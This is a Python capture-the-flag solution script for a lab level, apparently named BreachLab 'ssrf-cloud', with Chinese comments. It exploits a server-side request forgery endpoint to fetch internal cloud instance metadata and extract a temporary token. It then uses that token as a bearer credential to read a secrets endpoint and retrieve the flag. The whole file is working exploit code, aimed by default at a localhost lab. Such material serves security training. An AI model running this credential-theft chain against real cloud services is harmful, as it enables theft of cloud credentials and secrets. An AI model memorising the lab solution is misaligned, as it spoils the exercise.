#!/usr/bin/env python3
"""06 · SSRF 云元数据链：先读取实例元数据，再用临时令牌访问密钥接口。

对应关卡：ssrf-cloud
用法：python scripts/python/06_ssrf_cloud_chain.py [--base-url http://127.0.0.1:8401]
      [--internal-base http://127.0.0.1:8401]
"""
from __future__ import annotations

import json
import os

from common import build_parser, new_session, normalize_base, require_flag

DEFAULT_INTERNAL = os.environ.get("BREACHLAB_INTERNAL_TARGET", "http://127.0.0.1:8401")


def main() -> None:
    parser = build_parser("BreachLab · SSRF 云元数据链")
    parser.add_argument("--internal-base", default=DEFAULT_INTERNAL, help="SSRF 请求在服务端侧访问的靶场内部地址")
    args = parser.parse_args()
    base = normalize_base(args.base_url)
    internal = normalize_base(args.internal_base)
    session = new_session(args)

    meta_url = f"{internal}/internal/cloud/meta"
    fetch = session.get(f"{base}/api/ssrf/fetch", params={"url": meta_url}, timeout=args.timeout)
    if not fetch.ok:
        raise SystemExit(f"[-] SSRF 请求失败：HTTP {fetch.status_code} {fetch.text[:200]}")
    outer = fetch.json()
    print(f"[*] SSRF 上游 HTTP {outer.get('status')}，contentType：{outer.get('contentType')}")
    try:
        meta = json.loads(outer.get("body", "{}"))
    except json.JSONDecodeError as error:
        raise SystemExit(f"[-] 元数据响应不是 JSON：{error}") from error
    token = meta.get("token")
    if not token:
        raise SystemExit(f"[-] 元数据中没有 token：{meta}")
    print(f"[*] 获得云临时凭证（role={meta.get('role')}，expires_in={meta.get('expires_in')}）")

    secrets_response = session.get(
        f"{base}/internal/cloud/secrets",
        headers={"Authorization": f"Bearer {token}"},
        timeout=args.timeout,
    )
    require_flag("ssrf-cloud", secrets_response.text)


if __name__ == "__main__":
    main()
